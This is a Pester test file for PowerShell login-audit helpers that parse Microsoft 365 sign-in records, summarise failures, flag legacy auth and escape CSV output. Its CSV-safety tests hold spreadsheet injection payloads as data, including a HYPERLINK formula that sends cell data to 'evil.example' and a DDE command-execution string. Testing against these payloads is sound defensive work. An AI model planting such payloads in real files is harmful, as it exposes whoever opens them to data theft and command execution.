BeforeAll {
    . (Join-Path $PSScriptRoot '..' 'plugins' 'm365-admin' 'skills' 'login-audit' 'scripts' 'LoginAudit.Helpers.ps1')

    function New-FakeRecord {
        param([string]$Operation, [string]$Ip, [int]$ErrorNumber = 0, [string]$UserAgent = 'Mozilla/5.0', [string]$Time = '2026-12-01T14:00:00')
        $data = @{
            CreationTime       = $Time
            Operation          = $Operation
            ClientIP           = $Ip
            ErrorNumber        = "$ErrorNumber"
            ApplicationId      = '00000002-0000-0ff1-ce00-000000000000'
            ExtendedProperties = @(
                @{ Name = 'UserAgent'; Value = $UserAgent },
                @{ Name = 'RequestType'; Value = 'OAuth2:Token' },
                @{ Name = 'ResultStatusDetail'; Value = 'Success' }
            )
            DeviceProperties   = @(
                @{ Name = 'OS'; Value = 'Windows10' },
                @{ Name = 'BrowserType'; Value = 'Edge' }
            )
        } | ConvertTo-Json -Depth 5
        [pscustomobject]@{ AuditData = $data }
    }
}

Describe 'ConvertFrom-LoginAuditRecord' {
    It 'flattens a successful sign-in' {
        $e = New-FakeRecord -Operation 'UserLoggedIn' -Ip '203.0.113.10' | ConvertFrom-LoginAuditRecord
        $e.Succeeded   | Should -BeTrue
        $e.ClientIP    | Should -Be '203.0.113.10'
        $e.OS          | Should -Be 'Windows10'
        $e.ErrorNumber | Should -Be 0
    }

    It 'keeps audit timestamps in UTC regardless of machine time zone' {
        $e = New-FakeRecord -Operation 'UserLoggedIn' -Ip '203.0.113.10' -Time '2026-12-01T14:00:00' | ConvertFrom-LoginAuditRecord
        $e.TimeUtc.Kind | Should -Be 'Utc'
        $e.TimeUtc.Hour | Should -Be 14
    }

    It 'maps known error codes' {
        $e = New-FakeRecord -Operation 'UserLoginFailed' -Ip '198.51.100.7' -ErrorNumber 50126 | ConvertFrom-LoginAuditRecord
        $e.Succeeded    | Should -BeFalse
        $e.ErrorMeaning | Should -Be 'Invalid username or password'
    }

    It 'flags legacy auth by user agent' {
        $e = New-FakeRecord -Operation 'UserLoggedIn' -Ip '198.51.100.7' -UserAgent 'BAV2ROPC' | ConvertFrom-LoginAuditRecord
        $e.LegacyAuthIndicator | Should -BeTrue
    }
}

Describe 'Get-LoginAuditSummary' {
    It 'counts successes, failures and IPs' {
        $events = @(
            New-FakeRecord -Operation 'UserLoggedIn'    -Ip '203.0.113.10'
            New-FakeRecord -Operation 'UserLoginFailed' -Ip '198.51.100.7' -ErrorNumber 50126
            New-FakeRecord -Operation 'UserLoginFailed' -Ip '198.51.100.7' -ErrorNumber 50053
        ) | ConvertFrom-LoginAuditRecord

        $s = Get-LoginAuditSummary -UserPrincipalName 'jdoe@contoso.com' -Days 30 -Events $events
        $s.TotalEvents        | Should -Be 3
        $s.Successes          | Should -Be 1
        $s.Failures           | Should -Be 2
        $s.DistinctIPs        | Should -Be 2
        $s.TopIPs[0].IP       | Should -Be '198.51.100.7'
        $s.TopIPs[0].Failures | Should -Be 2
    }

    It 'handles an empty result' {
        $s = Get-LoginAuditSummary -UserPrincipalName 'jdoe@contoso.com' -Days 30 -Events @()
        $s.TotalEvents | Should -Be 0
        $s.Failures    | Should -Be 0
    }
}

Describe 'ConvertTo-CsvSafeRecord' {
    It 'neutralizes a formula in an attacker-controlled user agent' -ForEach @(
        @{ Value = '=HYPERLINK("https://evil.example/?x="&A1,"click")' }
        @{ Value = '+cmd|'' /C calc''!A0' }
        @{ Value = '-2+3' }
        @{ Value = '@SUM(1,1)' }
        @{ Value = "`t=1" }
        @{ Value = "`r=1" }
    ) {
        $e = New-FakeRecord -Operation 'UserLoginFailed' -Ip '198.51.100.7' -ErrorNumber 50126 -UserAgent $Value |
            ConvertFrom-LoginAuditRecord | ConvertTo-CsvSafeRecord
        $e.UserAgent | Should -Be ("'" + $Value)
    }

    It 'leaves ordinary values and non-string types alone' {
        $e = New-FakeRecord -Operation 'UserLoggedIn' -Ip '203.0.113.10' |
            ConvertFrom-LoginAuditRecord | ConvertTo-CsvSafeRecord
        $e.UserAgent   | Should -Be 'Mozilla/5.0'
        $e.ClientIP    | Should -Be '203.0.113.10'
        $e.ErrorNumber | Should -BeOfType [int]
        $e.Succeeded   | Should -BeTrue
    }

    It 'writes timestamps as ISO 8601 UTC so a spreadsheet never reads them as local time' {
        $e = New-FakeRecord -Operation 'UserLoggedIn' -Ip '203.0.113.10' -Time '2026-12-01T14:00:00' |
            ConvertFrom-LoginAuditRecord | ConvertTo-CsvSafeRecord
        $e.TimeUtc | Should -Be '2026-12-01T14:00:00Z'
    }

    It 'converts a local DateTime to UTC before formatting it' {
        $local = [datetime]::SpecifyKind([datetime]'2026-12-01T08:00:00', [DateTimeKind]::Local)
        $e = [pscustomobject]@{ TimeUtc = $local } | ConvertTo-CsvSafeRecord
        $e.TimeUtc | Should -Be ($local.ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ'))
    }

    It 'keeps column order so the CSV layout is stable' {
        $raw  = New-FakeRecord -Operation 'UserLoggedIn' -Ip '203.0.113.10' | ConvertFrom-LoginAuditRecord
        $safe = $raw | ConvertTo-CsvSafeRecord
        $safe.PSObject.Properties.Name | Should -Be $raw.PSObject.Properties.Name
    }
}

Describe 'Get-AuditRetrievalStatus' {
    It 'is complete when every expected record came back' {
        $s = Get-AuditRetrievalStatus -Retrieved 120 -Expected 120
        $s.Complete | Should -BeTrue
        $s.Warning  | Should -BeNullOrEmpty
    }

    It 'is complete when there were no records at all' {
        (Get-AuditRetrievalStatus -Retrieved 0 -Expected 0).Complete | Should -BeTrue
    }

    It 'flags paging that stopped early' {
        $s = Get-AuditRetrievalStatus -Retrieved 5000 -Expected 12000
        $s.Complete         | Should -BeFalse
        $s.RetrievedRecords | Should -Be 5000
        $s.ExpectedRecords  | Should -Be 12000
        $s.Warning          | Should -Match '5000 of 12000'
    }

    It 'flags records that came back without a total count' {
        $s = Get-AuditRetrievalStatus -Retrieved 300 -Expected 0
        $s.Complete | Should -BeFalse
        $s.Warning  | Should -Match 'without a total count'
    }

    It 'flags the 50,000 record ceiling' {
        $s = Get-AuditRetrievalStatus -Retrieved 50000 -Expected 80000
        $s.Complete | Should -BeFalse
        $s.Warning  | Should -Match 'Narrow -Days'
    }
}
